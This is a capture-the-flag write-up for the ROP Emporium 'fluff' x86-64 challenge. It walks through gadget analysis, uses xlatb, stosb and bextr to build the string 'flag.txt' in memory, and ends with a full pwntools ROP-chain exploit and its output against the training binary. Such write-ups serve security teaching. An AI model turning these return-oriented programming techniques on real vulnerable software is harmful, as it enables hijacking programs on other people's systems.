# Writeup: ROP Emporium - fluff (x86-64)

## Overview

**Challenge**: fluff  
**Architecture**: x86-64  
**Source**: [ROP Emporium](https://ropemporium.com/)

### Objective

This challenge requires us to construct a ROP chain that:
1. Writes the string `"flag.txt"` into writable memory using only characters
   found within the binary
2. Calls the `print_file()` function with a pointer to our constructed string
   in `rdi`

The twist: we cannot directly write arbitrary data. We must use obscure x86
instructions (`xlatb`, `stosb`) and limited gadgets to build the string
byte-by-byte.

## Initial Analysis

### Binary Behavior

The program accepts user input and crashes when we overflow the buffer:

```console
$ ./fluff
fluff by ROP Emporium
x86_64

You know changing these strings means I have to rewrite my solutions...
> foo
Thank you!

$ ./fluff
fluff by ROP Emporium
x86_64

You know changing these strings means I have to rewrite my solutions...
> AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Thank you!
Segmentation fault
```

**Buffer offset**: 40 bytes (can be verified with GDB or cyclic patterns)

### Available Functions

```bash
$ nm fluff | grep print_file
00000000000400510 t print_file
```

The `print_file` function exists and expects a filename string pointer in `rdi`.

---

## Gadget Analysis

Using tools like `ropper` or `ROPgadget`, we find these useful gadgets:

```asm
0x00000000004006a3 => pop rdi; ret;
0x000000000040062a => pop rdx; pop rcx; add rcx, 0x3ef2; bextr rbx, rcx, rdx; ret;
0x0000000000400610 => mov eax, 0; pop rbp; ret;
0x0000000000400628 => xlatb; ret;
0x0000000000400639 => stosb byte ptr [rdi], al; ret;
```

### Key Instructions Explained

**`xlatb`** - Table lookup translation:
```asm
al = byte [rbx + al]
```
Loads a byte from memory at address `rbx + al` into `al`. Originally used for
character translation tables.

**`stosb`** - Store string byte:
```asm
byte [rdi] = al
rdi = rdi + 1
```
Writes `al` to the address in `rdi`, then increments `rdi` by 1.

**`bextr`** - Bit field extract:
```asm
rbx = (rcx >> (rdx & 0xFF)) & ((1 << ((rdx >> 8) & 0xFF)) - 1)
```
Extracts a bit field from `rcx` based on `rdx` parameters. The lower byte of
`rdx` specifies the start bit, and the second byte specifies the length.

---

## Attack Strategy

### Step 1: Choose a Writable Memory Location

The BSS section is perfect because:
- It's writable
- It's initialized to zeros (our string will be null-terminated automatically)
- It's at a fixed address (no PIE in this binary)

```console
$ readelf -S fluff | grep -E "bss"
  [24] .bss              NOBITS           0000000000601038  00001038
```

**Target address**: `0x601038`

### Step 2: Find Characters in the Binary

We need to locate each character of `"flag.txt"` within the binary itself.

Using grep to find byte offsets:

```console
$ grep -obUaP "\x66" fluff | head -n 1
964:f
$ grep -obUaP "\x6c" fluff | head -n 1
569:l
$ grep -obUaP "\x61" fluff | head -n 1
982:a
$ grep -obUaP "\x67" fluff | head -n 1
975:g
$ grep -obUaP "\x2e" fluff | head -n 1
590:.
$ grep -obUaP "\x74" fluff | head -n 1
402:t
$ grep -obUaP "\x78" fluff | head -n 1
582:x
```

### Step 3: Calculate Actual Addresses

Find the base address of the LOAD segment:

```console
$ readelf -l fluff | grep LOAD
  LOAD           0x0000000000000000 0x0000000000400000 0x0000000000400000
  LOAD           0x0000000000000df0 0x0000000000600df0 0x0000000000600df0
```

**Base address**: `0x400000`

### Step 4: Handle the `bextr` Complication

The gadget at `0x40062a` performs:
```asm
pop rdx
pop rcx
add rcx, 0x3ef2    ; Adds constant to rcx!
bextr rbx, rcx, rdx
```

**Problem**: We can't directly set `rbx` to our desired address because `0x3ef2` is added to `rcx` first.

**Solution**: 
1. Set `rdx = 0x3f00` to configure `bextr` as a no-op (extracts 0x3f bits starting at bit 0, which preserves the lower bits)
2. Pre-subtract `0x3ef2` from the address we want in `rbx`

### Step 5: Calculate Pre-Adjusted Addresses

For character **'f'** at offset 964 (0x3c4):

```console
# Convert offset to hex
$ printf '%x\n' 964
3c4

# Add base address
$ echo "obase=16; ibase=16; 3C4 + 400000" | bc
4003C4

# Subtract the gadget's offset
$ echo "obase=16; ibase=16; 4003C4 - 3EF2" | bc
3FC4D2
```

**Character addresses after pre-compensation:**

| Char | Offset | Base+Offset | Pre-adjusted (for RCX) |
|------|--------|-------------|------------------------|
| f    | 964    | 0x4003C4    | 0x3FC4D2              |
| l    | 569    | 0x400239    | 0x3FC347              |
| a    | 982    | 0x4003D6    | 0x3FC4E4              |
| g    | 975    | 0x4003CF    | 0x3FC4DD              |
| .    | 590    | 0x40024E    | 0x3FC35C              |
| t    | 402    | 0x400192    | 0x3FC2A0              |
| x    | 582    | 0x400246    | 0x3FC354              |
| t    | 402    | 0x400192    | 0x3FC2A0              |

---

## ROP Chain Construction

### Pattern for Each Character

For each character, we execute this sequence:

```
1. pop rdx; pop rcx; add rcx, 0x3ef2; bextr rbx, rcx, rdx; ret
   └─> rdx = 0x3f00 (bextr mask)
   └─> rcx = <pre-adjusted address>
   └─> Result: rbx points to our character in memory

2. mov eax, 0; pop rbp; ret
   └─> Clear eax/al (sets al = 0)

3. xlatb; ret
   └─> al = byte [rbx + al] = byte [rbx + 0]
   └─> Loads our target character into al

4. stosb byte ptr [rdi], al; ret
   └─> Writes al to [rdi] and increments rdi
```

### First Character Only: Set RDI

Before writing the first character, we must set `rdi` to point to our BSS buffer:

```python
+ p64(0x4006a3)    # pop rdi; ret
+ p64(0x601038)    # BSS address
```

### Final Step: Call print_file

After writing all 8 characters, we call the target function:

```python
+ p64(0x4006a3)    # pop rdi; ret
+ p64(0x601038)    # pointer to "flag.txt" string
+ p64(0x400510)    # print_file()
```

---

## Final Exploit

```python
import pwn
import sys

_ = sys.stdout.buffer.write(
    b"A" * 40                       # Overflow buffer

    # Write 'f'
    + pwn.p64(0x000000000040062a)   # pop rdx; pop rcx; add rcx, 0x3ef2; bextr rbx, rcx, rdx; ret
    + pwn.p64(0x3f00)               # rdx = bextr mask
    + pwn.p64(0x3FC4D2)             # rcx = pre-adjusted address for 'f'
    + pwn.p64(0x0000000000400610)   # mov eax, 0; pop rbp; ret
    + pwn.p64(0x0)                  # rbp junk value
    + pwn.p64(0x0000000000400628)   # xlatb; ret (al = [rbx])
    + pwn.p64(0x00000000004006a3)   # pop rdi; ret
    + pwn.p64(0x601038)             # rdi = BSS start
    + pwn.p64(0x0000000000400639)   # stosb byte ptr [rdi], al; ret

    + pwn.p64(0x000000000040062b)   # pop rcx; add rcx, 0x3ef2; bextr rbx, rcx, rdx; ret
    + pwn.p64(0x3FC347)             # rcx = pre-adjusted address for 'l'
    + pwn.p64(0x0000000000400610)   # mov eax, 0; pop rbp; ret
    + pwn.p64(0x0)                  # rbp junk value
    + pwn.p64(0x0000000000400628)   # xlatb; ret
    + pwn.p64(0x0000000000400639)   # stosb byte ptr [rdi], al; ret

    + pwn.p64(0x000000000040062b)   # pop rcx; add rcx, 0x3ef2; bextr rbx, rcx, rdx; ret
    + pwn.p64(0x3FC4E4)             # rcx = pre-adjusted address for 'a'
    + pwn.p64(0x0000000000400610)   # mov eax, 0; pop rbp; ret
    + pwn.p64(0x0)                  # rbp junk value
    + pwn.p64(0x0000000000400628)   # xlatb; ret
    + pwn.p64(0x0000000000400639)   # stosb byte ptr [rdi], al; ret

    + pwn.p64(0x000000000040062b)   # pop rcx; add rcx, 0x3ef2; bextr rbx, rcx, rdx; ret
    + pwn.p64(0x3FC4DD)             # rcx = pre-adjusted address for 'g'
    + pwn.p64(0x0000000000400610)   # mov eax, 0; pop rbp; ret
    + pwn.p64(0x0)                  # rbp junk value
    + pwn.p64(0x0000000000400628)   # xlatb; ret
    + pwn.p64(0x0000000000400639)   # stosb byte ptr [rdi], al; ret

    + pwn.p64(0x000000000040062b)   # pop rcx; add rcx, 0x3ef2; bextr rbx, rcx, rdx; ret
    + pwn.p64(0x3FC35C)             # rcx = pre-adjusted address for '.'
    + pwn.p64(0x0000000000400610)   # mov eax, 0; pop rbp; ret
    + pwn.p64(0x0)                  # rbp junk value
    + pwn.p64(0x0000000000400628)   # xlatb; ret
    + pwn.p64(0x0000000000400639)   # stosb byte ptr [rdi], al; ret

    + pwn.p64(0x000000000040062b)   # pop rcx; add rcx, 0x3ef2; bextr rbx, rcx, rdx; ret
    + pwn.p64(0x3FC2A0)             # rcx = pre-adjusted address for 't'
    + pwn.p64(0x0000000000400610)   # mov eax, 0; pop rbp; ret
    + pwn.p64(0x0)                  # rbp junk value
    + pwn.p64(0x0000000000400628)   # xlatb; ret
    + pwn.p64(0x0000000000400639)   # stosb byte ptr [rdi], al; ret

    + pwn.p64(0x000000000040062b)   # pop rcx; add rcx, 0x3ef2; bextr rbx, rcx, rdx; ret
    + pwn.p64(0x3FC354)             # rcx = pre-adjusted address for 'x'
    + pwn.p64(0x0000000000400610)   # mov eax, 0; pop rbp; ret
    + pwn.p64(0x0)                  # rbp junk value
    + pwn.p64(0x0000000000400628)   # xlatb; ret
    + pwn.p64(0x0000000000400639)   # stosb byte ptr [rdi], al; ret

    + pwn.p64(0x000000000040062b)   # pop rcx; add rcx, 0x3ef2; bextr rbx, rcx, rdx; ret
    + pwn.p64(0x3FC2A0)             # rcx = pre-adjusted address for 't'
    + pwn.p64(0x0000000000400610)   # mov eax, 0; pop rbp; ret
    + pwn.p64(0x0)                  # rbp junk value
    + pwn.p64(0x0000000000400628)   # xlatb; ret
    + pwn.p64(0x0000000000400639)   # stosb byte ptr [rdi], al; ret

    + pwn.p64(0x00000000004006a3)   # pop rdi; ret
    + pwn.p64(0x601038)             # rdi = pointer to "flag.txt" in BSS
    + pwn.p64(0x00400510)           # print_file()
)
```

## Execution

```console
$ python3 exploit.py | ./fluff
fluff by ROP Emporium
x86_64

You know changing these strings means I have to rewrite my solutions...
> Thank you!
ROPE{a_placeholder_32byte_flag!}
Segmentation fault
```

## References

- [ROP Emporium - fluff](https://ropemporium.com/challenge/fluff.html)
- [Intel x86-64 Manual](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)
- [pwntools Documentation](https://docs.pwntools.com/)
